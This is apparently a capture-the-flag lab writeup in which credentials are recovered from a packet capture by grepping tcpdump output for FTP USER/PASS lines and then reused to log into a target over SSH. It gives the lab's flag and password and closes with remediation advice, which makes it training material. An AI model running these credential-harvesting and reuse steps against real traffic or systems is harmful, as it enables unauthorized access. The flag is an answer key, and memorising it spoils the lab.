# Writeup — Lab 02: Cleartext Credentials

- **Category:** Network  ·  **Difficulty:** Medium  ·  **Points:** 200
- **Flag:** `NEXIS{cl34rt3xt_cr3ds_r3us3d}`

## Scenario
A monitoring tool saved a packet capture (`~/capture.pcap`) of an old session that
used an unencrypted protocol. The student must recover the credentials from the
capture and reuse them to access the target over SSH.

## 1. Inspect the capture
Cleartext protocols like FTP send credentials in plain view:
```bash
tcpdump -r ~/capture.pcap -A | grep -Ei 'USER|PASS'
# or
strings ~/capture.pcap | grep -Ei 'USER|PASS'
```
This reveals:
```
USER operator
PASS Spr1ng!Water#2026
```

## 2. Credential reuse
The same credentials are reused on the SSH service of `target`:
```bash
ssh operator@target
# password: Spr1ng!Water#2026
cat flag.txt
```

## 3. Flag
```
NEXIS{cl34rt3xt_cr3ds_r3us3d}
```

## 4. Why it worked
FTP transmits `USER`/`PASS` without encryption, so anyone who can read the traffic
recovers the password. The account also **reused** the same password on SSH.

## 5. Remediation
- Replace cleartext protocols (FTP, Telnet) with encrypted ones (FTPS/SFTP, SSH).
- Never reuse passwords across services.
- Enforce unique, rotated service credentials.

## References
- TryHackMe — Wireshark: The Basics: https://tryhackme.com/room/wiresharkthebasics
- HackTricks — Pentesting FTP: https://book.hacktricks.xyz/network-services-pentesting/pentesting-ftp
